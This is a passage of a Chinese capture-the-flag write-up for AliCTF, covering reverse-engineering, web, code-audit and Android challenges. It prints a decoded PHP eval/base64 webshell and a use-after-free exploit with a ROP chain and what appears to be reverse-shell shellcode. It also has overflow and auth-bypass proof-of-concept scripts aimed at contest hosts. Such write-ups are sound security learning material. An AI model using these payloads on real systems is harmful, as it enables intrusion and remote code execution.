81, 66, 28, 40, 90, 58, 81, 40, 30, 75, 1, 27, 19, 75, 28, 23, 75, 77, 1, 28, 1, 43, 52, 31, 19, 75, 81, 40, 30, 75, 1, 27, 75, 77, 35, 47, 59, 71, 71, 71, 73, 21, 4, 37, 51, 40, 4, 7, 91, 7, 4, 37, 77, 49, 4, 7, 91, 70, 4, 37, 49, 51, 4, 51, 91, 4, 37, 70, 6, 4, 7, 91, 91, 4, 37, 51, 70, 4, 7, 91, 49, 4, 37, 51, 6, 4, 7, 91, 91, 4, 37, 51, 70, 21, 47, 93, 8, 10, 58, 82, 59, 71, 71, 71, 82, 59, 71, 71, 29, 29, 47);
$do_me="";
for($i=0;$i<count($order);$i++)
{$do_me=$do_me.$terms[$order[$i]];}
echo $do_me;
?>
```

好熟悉,中间思路请参考http://drops.wooyun.org/tips/2988

自己解码也很简单,得到

```
if(isset($_POST["\109\x33\110\103\x44\79\x54\x74\51\x44\79\x54\x76\109\x35\108\x7A\x6B\97\x70\x44\79\x54\97\49\x31\x41\x54\97\108\x69\98\97\x62\97\x44\65\x53\x48\x69\110\x63\x44\79\x54\99\x6F\109"])) { eval(base64_decode($_POST["\109\51\110\x67\x44\79\x54\116\51\x44\79\x54\x76\109\x35\x6C\x7A\x6B\97\x70\x44\79\x54\97\x31\x31\x41\x54\97\x6C\x69\x62\97\x62\97\x44\x41\83\x48\x69\110\99\x44\79\x54\x63\x6F\109"])); }
```

默默的echo发现不对,颤栗的双手默默的看着解不出来的值,说好的八进制怎么会有9呢...队友说,不要太认真,把他当10进制ASCII看待吧...于是我就默默信了...

最终三个人得到不同的奇葩版本,一综合flag就有了

```
m3ngD0Tt3D0Tvm5lzkapD0Ta11ATalibabaa11ATalibabaDASHncD0Tcom
m3ng.t3.vm5lzkap.a11@alibabaa11@alibaba-nc.com
m3ng.t3.vm5lzkap.a11@alIbaba-inc.com
m3ng.t3.vm5lzkap.a11@alibaba-inc.com
```

---

##### Reverse-500

> 请分析Ch5.exe，该程序在reverse500.alictf.com上监听55555端口且存在多个漏洞。
> 尝试利用这些漏洞控制Ch5.exe去读取服务端C盘根目录下的succ.txt内容并提交。
> 目标操作系统win2008-sp2 / x32。
> 题目下载地址：点击下载

拉进IDA中分析函数流程.程序accept连接后开启一个线程,线程首先建立一个大小为1024字节的对象A,然后recv1280字节数据,进入sub_401620函数

![img](./images/25.webp)

在sub_401620函数中,程序对接受数据4-8字节进行判断

![img](./images/26.webp)

当v10为0x2222时call进sub_401270函数

![img](./images/27.webp)

在sub_401270函数中,程序首先向对象A+4的偏移地址复制0x80字节数据.然后从对象A+4的偏移开始读取又发送数据+12的数量的字节数发向客户端.而对象分配后

![img](./images/28.webp)

![img](./images/29.webp)

在对象的0x84,0x88,0x8c地址出存放了kernel32,ntdll和对象的地址.所以这个内存泄漏漏洞用来过ASLR.

当v10为0x3333时call进sub_401380函数

![img](./images/30.webp)

该函数中sub_401550函数把对象A给释放了,然后有按照接受数据指定大小分配了一个空间.UAF

当v10为0x5555时调用对象A中的某个虚函数

![img](./images/31.webp)

结合上步的UAF用来获得任意代码执行.首先根据泄漏的基址过ALSR和构造ROP过DEP.

Exp如下

```
#coding:utf-8

from socket import *
import struct

s = socket(AF_INET, SOCK_STREAM)

#s.connect(('192.168.206.133', 55555))
s.connect(('42.120.63.122', 55555))

#leak memory
offset = '\x0c\x00\x00\x00'
data_type = struct.pack('I', 0x2222)

malloc_size = struct.pack('I', 0x400 + 0xc + 4)

send_data = offset + data_type
send_data += '\x90'*(0x500 - len(send_data))

s.send(send_data)

recv_data = s.recv(1024)
kernel32_base = struct.unpack('I', recv_data[0x80:0x84])[0]
nt_base = struct.unpack('I', recv_data[0x84:0x88])[0]
object_add = struct.unpack('I', recv_data[0x88:0x8c])[0]
print 'address of kernel32,ntdll,object are', hex(kernel32_base), hex(nt_base), hex(object_add)

#UAF
offset = struct.pack('I', 0x100)
data_type = struct.pack('I', 0x3333)

nop = '\x90' * (0x100 - 8)

malloc_size = struct.pack('I', 0x400 + 0x100 + 4)

send_data = offset + data_type + nop+ malloc_size
send_data += struct.pack('I', object_add+4)
send_data += '\x90'*8

#virtualprotect
send_data += struct.pack('I', kernel32_base+0x1DC3)

#xchg eax,esp; pop; pop; pop; ret 4
send_data += struct.pack('I', nt_base + 0x7907)

new_object_offset = len(offset + data_type + nop+ malloc_size)
send_data += struct.pack('I', object_add + 0x164-new_object_offset)
send_data += struct.pack('I', object_add + 0x164-new_object_offset)
send_data += struct.pack('I', 0x1000)
send_data += '\x40\x00\x00\x00'
send_data += struct.pack('I', object_add)

send_data += '\x90'*(0x164 - len(send_data))

shellcode =  "\xfc\xe8\x89\x00\x00\x00\x60\x89\xe5\x31\xd2\x64\x8b\x52\x30"
shellcode += "\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28\x0f\xb7\x4a\x26\x31\xff"
shellcode += "\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\xc1\xcf\x0d\x01\xc7\xe2"
shellcode += "\xf0\x52\x57\x8b\x52\x10\x8b\x42\x3c\x01\xd0\x8b\x40\x78\x85"
shellcode += "\xc0\x74\x4a\x01\xd0\x50\x8b\x48\x18\x8b\x58\x20\x01\xd3\xe3"
shellcode += "\x3c\x49\x8b\x34\x8b\x01\xd6\x31\xff\x31\xc0\xac\xc1\xcf\x0d"
shellcode += "\x01\xc7\x38\xe0\x75\xf4\x03\x7d\xf8\x3b\x7d\x24\x75\xe2\x58"
shellcode += "\x8b\x58\x24\x01\xd3\x66\x8b\x0c\x4b\x8b\x58\x1c\x01\xd3\x8b"
shellcode += "\x04\x8b\x01\xd0\x89\x44\x24\x24\x5b\x5b\x61\x59\x5a\x51\xff"
shellcode += "\xe0\x58\x5f\x5a\x8b\x12\xeb\x86\x5d\x68\x33\x32\x00\x00\x68"
shellcode += "\x77\x73\x32\x5f\x54\x68\x4c\x77\x26\x07\xff\xd5\xb8\x90\x01"
shellcode += "\x00\x00\x29\xc4\x54\x50\x68\x29\x80\x6b\x00\xff\xd5\x50\x50"
shellcode += "\x50\x50\x40\x50\x40\x50\x68\xea\x0f\xdf\xe0\xff\xd5\x89\xc7"
shellcode += "\x68\x17\x58\xe5\x74\x68\x02\x00\xfc\x15\x89\xe6\x6a\x10\x56"
shellcode += "\x57\x68\x99\xa5\x74\x61\xff\xd5\x68\x63\x6d\x64\x00\x89\xe3"
shellcode += "\x57\x57\x57\x31\xf6\x6a\x12\x59\x56\xe2\xfd\x66\xc7\x44\x24"
shellcode += "\x3c\x01\x01\x8d\x44\x24\x10\xc6\x00\x44\x54\x50\x56\x56\x56"
shellcode += "\x46\x56\x4e\x56\x56\x53\x56\x68\x79\xcc\x3f\x86\xff\xd5\x89"
shellcode += "\xe0\x4e\x56\x46\xff\x30\x68\x08\x87\x1d\x60\xff\xd5\xbb\xf0"
shellcode += "\xb5\xa2\x56\x68\xa6\x95\xbd\x9d\xff\xd5\x3c\x06\x7c\x0a\x80"
shellcode += "\xfb\xe0\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x53\xff\xd5";

send_data += shellcode
send_data += '\x90'*(0x500 - len(send_data))

s.send(send_data)

print s.recv(1024)

#code excute
offset = '\x0c\x00\x00\x00'

data_type = struct.pack('I', 0x5555)

malloc_size = struct.pack('I', 0x400 + 0xc + 4)

send_data = offset + data_type
send_data += '\x90'*(0x500 - len(send_data))

s.send(send_data)

print s.recv(1024)
```

---

#### 0x04 WebB

##### WEBB-100

> 登录进来以后
> http://web100b.alictf.com/3ef067863a6db0a7fc218aceaee9366b.php

登陆之后抓包,可以看到hi xbb(熊宝宝?),然后Cookie有username,isadmin,修改都会出错(敢不敢按照程序来),Sign=df00ea56c4d2e709dbacf0eddf00ea56469b9e30

组合修改,Sign掐指一算40位,仔细一盯有重复,去掉前8位解码MD5为xbb0

然后构造admin1即可

![img](./images/32.webp)

---

##### WEBB-200

> Casper写了一个安全的获取页面响应的接口给大家用，他真的安全吗？
> http://web200b.alictf.com/5b03e4d1a8cefc5121e1c1c0dd9b1cdc.php

黑盒脑洞,试了很久没有相出所以然,以为是curl -i的各种解法,各种查资料得到这个

taobao.com@xxx,终于有反应了..

![img](./images/33.webp)

---

##### WEBB-300

> 白帽子的秘密
>  http://web300b.alictf.com/b5688aa7c3f8387400a3449077f9bd65.php

开始感觉题目好简单 :) 抓拍到了好幸福

![img](./images/34.webp)

于是一晚上熬夜后收到了这个

![img](./images/35.webp)

瞬间凌乱了啊,开始搞题目,先是Flash,crossdomain.xml为*,试了CSRF的POC

![img](./images/36.webp)

这是赛后访问502,正常可以读到flag.php,傻傻以为这样就可以拿到Key了,提交进URL...查看日志根本没请求...心碎..

接着是分析whitehat图片,binwalk发现还藏了个rar,猜了半天脑洞原来密码是比赛网址,内容

```
e.g.: *.php?img=exp
```

题目是和xss一样,提交题目页面加img参数...

这个在分析d4.swf文件时有看到:

```
 public dynamic class MainTimeline extends MovieClip {

        public var img:String;
        public var req:URLRequest;
        public var loader:Loader;

        public function MainTimeline(){
            addFrameScript(0, this.frame1);
        }
        public function completed(_arg1:Event):void{
            this.addChild(this.loader);
        }
        function frame1(){
            try {
                ExternalInterface.call("eval", "location.href='http://www.alictf.com/';");
            } catch(errObject:Error) {
                img = loaderInfo.parameters["img"];
                req = new URLRequest(img);
                loader = new Loader();
                loader.load(req);
                loader.contentLoaderInfo.addEventListener(Event.COMPLETE, completed);
            };
        }

    }
```

当时感觉img即使load进来也x不成,必须自己指定一个swf才行,反而想是img直接Reflect-X到Firefox...被Chrome Protect,思路还是不对.

最后发现居然有上传,可惜自己没扫目录的...可以上传flash图片文件,然后在img处调用flash文件执行代码读flag文件,进行CSRF.

---

##### WEBB-400

> 一串奇怪的数字？你能帮忙揭开谜底吗？
> http://web400b.alictf.com/e708f572003bfc59728030f46fb71372.php

打开是个数字:2032687698

我忍住没加这个QQ号找他问flag...

手残加到url后直接请求下载到文件,是个管理员日志,大致是配置lnmp以及各种工具环境,最后有些目录信息,比如web400a有关的nidongde...最后没时间也没去做.

---

##### WEBB-500

> 好吃的饼干........ Casper吃了一块又一块........
> hint：一定要给我么？绕过试试？别忘了看URL哦。
> http://web500b.alictf.com/26b8f91a01158be64de4cd299cf16f53.php

又是脑洞题目...curl -i之后发现根本不需要提交cookie,

http://web500b.alictf.com/ee11cbb19052e40b07aac0ca060c23ee.php

说是可以执行命令的...可是一直没返回...读了下
http://web500b.alictf.com/js/user.js
想不出所以然,就忽略了...

---

#### 0x05 CodeSafe

##### CodeSafe-100

> 在域名为 codesafe100.alictf.com 的32位主机的 30000 端口上开放了一个服务。
> 其源代码文件为 rpc_libevent_server.cpp。
> 在这个服务程序中存在1个安全漏洞。请通过阅读源代码来找到漏洞，并向该服务器发送请求尝试触发。
> 如果发送的请求能够触发漏洞，在服务器的响应数据中会给出一个32位的MD5值作为flag，示例如下：
> Flag: DC80A72CBBB71C1F6CB98E3C2935B2C0
> 注意：请求中的token字段为每位选手的认证哈希值（详见账号注册邮件中分配的user_token）。
> 每个合法的token仅有 5 次提交请求的机会，超过之后，该token的请求会被丢弃。

根据socket_read_callback函数知SafeCode系列协议为:
Token_len(1字节) + Token + funcid(1字节) + data_len(4字节) + data
SafeCode100有漏洞的函数为rpc_function_1:

![img](./images/37.webp)

mtl为unsigned short类型，而temp.tl和tl最大表示值为511和199

![img](./images/38.webp)

而511*199 = 101689 = 0x18D39
超出了unsigned short能表示的最大值.所以当temp.tl和tl足够大时,会发生整数溢出.

POC:

```
#coding:utf-8

from socket import *
import struct
import time

s = socket(AF_INET, SOCK_STREAM)

s.connect(('223.6.253.103', 30000))

token = 'bab1e617f537b121033058a5795e37e0'
len_token = '\x20'

f_id = '\x02'

data = '\x48\x48\x00\x00'
#data += '\xcc'*4
data += struct.pack('I', time.time())
data += '\x02\x00\x00\x00'
data += 'sdatsts-afu\x00\x00\x00\x00\x00'

url = 'http://alibaba.com/'
url += 'a'*(256-len(url))
len_url = len(url)

data += struct.pack('I', len_url)
data += url

len_data = len(data)

send_data = len_token + token + f_id + struct.pack('>I', len_data) + data

print send_data
s.send(send_data)
print s.recv(1024)
```

---

##### CodeSafe-200

> 在域名为 codesafe200.alictf.com 的32位主机的 30000 端口上开放了一个服务。
>  其源代码文件为 rpc_libevent_server.cpp。
>  在这个服务程序中存在1个安全漏洞。请通过阅读源代码来找到漏洞，并向该服务器发送请求尝试触发。
>  如果发送的请求能够触发漏洞，在服务器的响应数据中会给出一个32位的MD5值作为flag，示例如下：
>  Flag: DC80A72CBBB71C1F6CB98E3C2935B2C0
>  注意：请求中的token字段为每位选手的认证哈希值（详见账号注册邮件中分配的user_token）。
>  每个合法的token仅有 4 次提交请求的机会，超过之后，该token的请求会被丢弃。
>  题目下载地址：点击下载

漏洞所在函数为rpc_function_2

![img](./images/39.webp)

buffer空间为512字节，传入的data数据最大长度为511字节

![img](./images/40.webp)

函数要求的输入格式为tag = value但是函数最后用sprintf把line(data)和tag和value都打印到只有512字节的buffer中,如果符合输入格式要求且剩余字节用空格填充会照成溢出.

POC:

```
#coding:utf-8

from socket import *
import struct

s = socket(AF_INET, SOCK_STREAM)

s.connect(('42.120.63.194', 30000))

token = 'bab1e617f537b121033058a5795e37e0'
len_token = '\x20'

f_id = '\x02'

data = '  ' + 'a'*60 + '=' + '1834567890123456'
data += ' '* (510 - len(data))
len_data = len(data)

send_data = len_token + token + f_id + struct.pack('>I', len_data) + data

print send_data

s.send(send_data)

print s.recv(1024)
```

---

##### CodeSafe-300

> 在域名为 codesafe300.alictf.com 的32位主机的 30000 端口上开放了一个服务。
> 其源代码文件为 rpc_libevent_server.cpp。
> 在这个服务程序中存在1个 缓冲区溢出 漏洞。请通过阅读源代码来找到漏洞，并向该服务器发送请求尝试触发。
> 如果发送的请求能够触发漏洞，在服务器的响应数据中会给出一个32位的MD5值作为flag，示例如下：
> Flag: DC80A72CBBB71C1F6CB98E3C2935B2C0
> 注意：请求中的token字段为每位选手的认证哈希值（详见账号注册邮件中分配的user_token）。
> 每个合法的token仅有 3 次提交请求的机会，超过之后，该token的请求会被丢弃。

漏洞出现在函数rpc_fuction_2中

![img](./images/41.webp)

p为请求URL的绝对路径

r分配被了256字节空间

URL的大小也为256

![img](./images/42.webp)

一个符合函数要求格式的URL如:

http:// alibaba.com/xxxx

其中"http:// alibaba.com/"为20个字节,而/temporary folder/2014-08/有26个字节.所以如果提供一个256字节的URL,绝对路径有236字节,被sprintf打印后有262字节,就照成了溢出.

POC:

```
#coding:utf-8

from socket import *
import struct
import time

s = socket(AF_INET, SOCK_STREAM)

s.connect(('223.6.253.103', 30000))

#token = 'bab1e617f537b121033058a5795e37e0'
token = 'afc0f1402e0439fb57e87b45ab456b37'
len_token = '\x20'

f_id = '\x02'

data = '\x48\x48\x00\x00'
#data += '\xcc'*4
data += struct.pack('I', time.time())
data += '\x02\x00\x00\x00'
data += 'sdatsts-afu\x00\x00\x00\x00\x00'

url = 'http://alibaba.com/'
url += 'a'*(256-len(url))
len_url = len(url)

data += struct.pack('I', len_url)
data += url

len_data = len(data)

send_data = len_token + token + f_id + struct.pack('>I', len_data) + data

print send_data

s.send(send_data)

print s.recv(1024)
```

---

##### CodeSafe-400

> 在域名为 codesafe400.alictf.com 的32位主机的 30000 端口上开放了一个服务。
>  其源代码文件为 rpc_libevent_server.cpp。
>  在这个服务程序中存在1个安全漏洞。请通过阅读源代码来找到漏洞，并向该服务器发送请求尝试触发。
>  如果发送的请求能够触发漏洞，在服务器的响应数据中会给出一个32位的MD5值作为flag，示例如下：
>  Flag: DC80A72CBBB71C1F6CB98E3C2935B2C0
>  注意：请求中的token字段为每位选手的认证哈希值（详见账号注册邮件中分配的user_token）。
>  每个合法的token仅有 2 次提交请求的机会，超过之后，该token的请求会被丢弃。

这个不得不吐槽下,缩进简直太美

只要程序执行到system函数就会返回key

![img](./images/43.webp)

但是这个地方坑了我好长时间...一直以没看出来=0=

![img](./images/44.webp)

看出来之后就好做了

![img](./images/45.webp)

Guest密码判断后又调用了一次function1函数,用来除掉空格.而szUser又temp.user的前63个字节复制来.

![img](./images/46.webp)

所以只需要admin+64*'\x20'+a这样的字符串即可饶过

POC:

```
#include<stdio.h>
#include<string.h>
#include<ctype.h>
#include<malloc.h>
#include<time.h>

void function3(char m[],char k[],char r[])
{
   int i,j,s=0;
   j=strlen(k);
   for(i=0;m[i];i++)
      m[i]=tolower(m[i]);
   for(i=0;m[i];i++)
      if(isalpha(m[i]))
      {
           r[i]=(m[i]-'a'+k[s%j]-'a')%26+'a';
           s++;
      }
      else
           r[i]=m[i];
   r[i]=0;
   for(i=0;r[i];i++)
      r[i]=toupper(r[i]);
}

int main()
{
    char pass[64] = {0}, value[64];

    memcpy(pass, "aiwtnbx", 7);
    function3(pass, "admin", value);

    printf("%s", value);

        if(strcmp(value,"ALIBABA") == 0)
            printf("%s", "True");
        else
           printf("%s", "false");
    return 0;
}
```

---

#### 0x06 EvalAPK

##### EvilAPK-100

> APK在执行过程中使用了一个文件作为输入，请问该文件的名称是什么？（不需要路径）
> 题目下载地址：点击下载

FirstBlood.三人不熟悉APK,也没有相应的分析环境,本要做Web100,看了半天(比赛前期地址泄漏了)没解决掉,看到APK100提交的很欢乐,就做了,没想到String一下出来了.

![img](./images/47.webp)

提交inputfile解决

---

##### EvilAPK-200

> 请分析static_analysis.apk安装包。
> 分析出在静态代码中有多少个地方调用了sendSMS方法（不包括该方法本身且flag为数字）
> 题目下载地址：点击下载

用apktool d xx.apk反编译后,来find命令

![img](./images/48.webp)

如上图是在Kali下History...

---

##### EvilAPK-300

> 该破解程序jscrack主界面包含两个控件：
>  1）URL输入框
>  2）进入”按钮“
>  要求自己构造一个网页，并把网页对应的URL输入到URL输入框控件，然后，点击”进入”按钮，jscrack会打开webview浏览你的网页，如果jscrack能弹出一个Toast，就证明已经成功破解，同时Toast显示的内容就是这个题目的flag。
>  题目下载地址：点击下载

看题意与WEBView漏洞有关,就去搜索相关资料

得到一个测试接口的POC

![img](./images/49.webp)

有了存在问题的接口SmokeyBear,就继续科普什么是Toast,怎么输出toast以及接口怎么利用,模仿wooyun的检测页面,最后试了用接口.showToast()真的出来了...参考如下文章:

![img](./images/50.webp)

放到server上测试如下页面

![img](./images/51.webp)

用jscrack访问,得到flag

其他APK题目队伍没人熟悉.不得不放弃...感谢APK出题者前面三关都不难...

#### 0x07 AfterAll

Thx AliCTF.

::L Team::
